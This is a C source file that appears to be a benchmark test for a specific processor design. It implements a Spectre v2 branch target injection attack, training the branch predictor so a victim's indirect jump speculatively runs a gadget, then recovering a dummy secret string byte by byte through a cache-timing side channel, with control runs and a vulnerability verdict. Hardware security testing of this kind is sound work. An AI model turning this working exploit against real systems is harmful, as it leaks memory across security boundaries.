/**
 * spectre-v2: Branch Target Injection via the Indirect Target Table, multi-byte.
 *
 * Cross-site injection using the ITT geometry of the current preset: 32
 * direct-mapped entries, idx = pc[5:1]^fold[4:0], tag = pc[14:6]^fold[13:5]
 * (rapt_bpu.sv), fold = ghr[13:0]^ghr[27:14] (rapt_predict_history.sv).  PC
 * bits >= 15 are in neither, so two JALRs exactly 32 KiB apart are exact
 * aliases when the fold matches (sc_hist_prime canonicalizes ghr[27:0]).
 * The attacker site trains the shared ITT
 * entry to a gadget; the victim site (architectural target benign) then
 * transiently redirects to it.  Redirect needs a BTB INDR tag match
 * (rapt_bpu.sv), so the victim site is executed first to populate it.  This
 * alias delta is preset-specific: the positive control validates the channel
 * and reports INCONCLUSIVE if a future BPU revision changes the ITT geometry.
 *
 * Transient window: with EarlyBranchRecovery=1 (rapt_backend.sv) an indirect
 * misprediction flushes as soon as the jalr resolves, so the stub delays its
 * target with a non-early-out divider chain (sc_alias.h SC_ITT_DELAY) to hold
 * the wrong-path gadget open long enough to allocate L1.  A same-site injection
 * control (sc_inject_pos_l1) certifies the redirect+window machinery itself;
 * if it fails the verdict is INCONCLUSIVE, never a false NOT_VULNERABLE.
 *
 * Multi-byte: the gadget leaks secret_str[leak_index]; leak_index walks the
 * secret string and each byte is recovered from the probe argmax (canonical
 * readMemoryByte accumulation).
 *
 * Transient isolation: training the attacker site architecturally executes its
 * gadget, so probe[secret] is evicted from L1D AFTER training and BEFORE the
 * trigger with unrolled congruent loads (no branches, so the GHR-sensitive ITT
 * redirect survives).  Scoring is L1-only: the inclusive L2 copy of the training
 * residue remains, so only a transient L1 refill counts.  Without this, the
 * architectural training touch alone would register a "leak" even on a core
 * with no speculation.  The null arm trains to gadget_null for specificity.
 * A history preamble runs before both sites so the ITT fold (ghr[27:0]) matches
 * at train/query.
 */
#include "bench.h"

#ifndef SECURITY_ATTACK_ROUNDS
#define SECURITY_ATTACK_ROUNDS 60
#endif
#ifndef SECURITY_SECRET_LEN
#define SECURITY_SECRET_LEN 8
#endif
#define TRAIN_ROUNDS 30

static uint8_t probe_array[SC_PROBE_ENTRIES * SC_PROBE_STRIDE]
    __attribute__((aligned(SC_PAGE_BYTES)));

static const char secret_str[] = "The Magic Words are Squeamish Ossifrage.";
static volatile uint32_t leak_index;

__attribute__((noinline))
static void gadget_secret(void) {
  volatile uint8_t tmp =
      probe_array[(uintptr_t)(uint8_t)secret_str[leak_index] * SC_PROBE_STRIDE];
  (void)tmp;
}

__attribute__((noinline))
static void gadget_null(void) {
  volatile uint8_t tmp = probe_array[0];
  (void)tmp;
}

__attribute__((noinline))
static void benign(void) {
  /* Minimal architectural call target: do nothing, just return. */
}

static void *tgt_attack;
static void *tgt_victim;

/* One injection round.  Eviction runs BEFORE training to clear the probe, and
 * a GHR-preserving L1-line eviction runs AFTER training to strip the
 * architectural training residue; only a transient L1 refill then scores.  The
 * null arm (gadget_null) controls specificity. */
static void inject_round(sc_alias_t *al, const sc_geom_t *g) {
  sc_evict_capacity(g);
  volatile uint8_t sink = (uint8_t)secret_str[leak_index];
  (void)sink;
  sc_fence();
  sc_hist_prime();
  al->b(&tgt_victim);
  for (int t = 0; t < TRAIN_ROUNDS; t++) {
    sc_hist_prime();
    al->a(&tgt_attack);
  }
  sc_evict_l1_line(&probe_array[(uintptr_t)(uint8_t)secret_str[leak_index]
                                * SC_PROBE_STRIDE], g);
  sc_hist_prime();
  al->b(&tgt_victim);
  sc_fence();
}

static int read_byte(int idx, sc_alias_t *al, const sc_geom_t *g,
                     uint32_t tries, uint32_t *score) {
  leak_index = (uint32_t)idx;
  tgt_attack = (void *)gadget_secret;
  tgt_victim = (void *)benign;
  sc_score_t atk;
  sc_score_reset(&atk);
  for (uint32_t t = 0; t < tries; t++) {
    inject_round(al, g);
    sc_probe_array_l1(probe_array, g, &atk, 0x2222 + t);
    atk.rounds++;
  }
  int best = sc_argmax(&atk);
  *score = atk.hits[best];
  return best;
}

int main(void) {
  if (sc_time_selfcheck("spectre-v2") != 0)
    return 1;
  sc_geom_t g;
  sc_calibrate(&g);
  if (sc_evict_selftest(&g) != 0) {
    printf("SCRESULT spectre-v2 ERROR reason=evict\n");
    return 1;
  }

  sc_alias_t al;
  if (sc_alias_make(&al, SC_DELTA_ITT, sc_itt_stub, sc_itt_stub_len()) != 0) {
    printf("SCRESULT spectre-v2 SKIP reason=no-alias-arena\n");
    printf("[spectre-v2] SKIP: cannot build a 32 KiB alias pair here\n");
    return 0;
  }

  for (int i = 0; i < SC_PROBE_ENTRIES; i++)
    probe_array[(uintptr_t)i * SC_PROBE_STRIDE] = 0;
  sc_fence();
  uint32_t R = SECURITY_ATTACK_ROUNDS;

  /* Positive control: architectural gadget call must register. */
  leak_index = 0;
  int expect = (uint8_t)secret_str[0];
  sc_score_t pos;
  sc_score_reset(&pos);
  for (uint32_t r = 0; r < R; r++) {
    sc_evict_capacity(&g);
    sc_fence();
    gadget_secret();
    sc_fence();
    sc_probe_array_pos_l1(probe_array, &g, &pos, 0xb0b + r, expect);
    pos.rounds++;
  }
  int pos_ok = sc_pos_ok(&pos, expect, R);
  /* Injection control: a same-site indirect misprediction must leak, certifying
   * the ITT-redirect + transient-window machinery independent of the cross-site
   * alias.  Without it a short window or broken ITT would masquerade as immunity. */
  int inj_ok = sc_inject_pos_l1(al.a, gadget_secret, benign, probe_array, &g,
                                expect, R);
  int ctrl_ok = pos_ok && inj_ok;
  printf("[spectre-v2] controls probe=%d inject=%d\n", pos_ok, inj_ok);

  /* Multi-byte leak: walk the secret string. */
  uint8_t recovered[SECURITY_SECRET_LEN];
  uint32_t scores[SECURITY_SECRET_LEN];
  int matched = 0;
  printf("[spectre-v2] leaking %d bytes via ITT injection (delta=0x%x):\n",
         SECURITY_SECRET_LEN, (unsigned)SC_DELTA_ITT);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++) {
    int got = read_byte(i, &al, &g, R * 5, &scores[i]);
    recovered[i] = (uint8_t)got;
    int ok = (got == (uint8_t)secret_str[i]);
    matched += ok;
    printf("  [%2d] want=0x%02x '%c' got=0x%02x '%c' score=%u/%u %s\n",
           i, (uint8_t)secret_str[i],
           (secret_str[i] > 31 && secret_str[i] < 127) ? secret_str[i] : '?',
           got, (got > 31 && got < 127) ? got : '?',
           (unsigned)scores[i], (unsigned)(R * 5), ok ? "OK" : "miss");
  }

  /* Rigorous single-byte verdict with a null arm (gadget_null) at byte 0. */
  leak_index = 0;
  sc_score_t atk, nul;
  sc_score_reset(&atk);
  sc_score_reset(&nul);
  for (uint32_t r = 0; r < R * 5; r++) {
    tgt_attack = (void *)gadget_secret;
    tgt_victim = (void *)benign;
    inject_round(&al, &g);
    sc_probe_array_l1(probe_array, &g, &atk, 0x2222 + r);
    atk.rounds++;
    tgt_attack = (void *)gadget_null;
    inject_round(&al, &g);
    sc_probe_array_l1(probe_array, &g, &nul, 0x3333 + r);
    nul.rounds++;
  }
  sc_decision_t d = sc_decide(&atk, &nul, expect, ctrl_ok);
  sc_result_inj("spectre-v2", &d, pos_ok, inj_ok, expect, R * 5, &g);

  int multibit_ok = ctrl_ok && matched >= (SECURITY_SECRET_LEN + 1) / 2;
  printf("SCRESULT spectre-v2-multibit %s pos=%d inj=%d leaked=%d/%d rounds=%u\n",
         !ctrl_ok ? "INCONCLUSIVE" : (multibit_ok ? "VULNERABLE" : "NOT_VULNERABLE"),
         pos_ok, inj_ok, matched, SECURITY_SECRET_LEN, (unsigned)R);
  printf("[spectre-v2] recovered %d/%d bytes: ", matched, SECURITY_SECRET_LEN);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++)
    putchar((recovered[i] > 31 && recovered[i] < 127) ? recovered[i] : '?');
  putchar('\n');
  if (d.verdict == SC_VULNERABLE || multibit_ok)
    printf("[spectre-v2] VULNERABLE: multi-byte ITT cross-site injection leak\n");
  else if (!ctrl_ok)
    printf("[spectre-v2] INCONCLUSIVE: probe=%d inject=%d control failed\n",
           pos_ok, inj_ok);
  else
    printf("[spectre-v2] NOT VULNERABLE or insufficient signal\n");
  sc_alias_free(&al);
  return 0;
}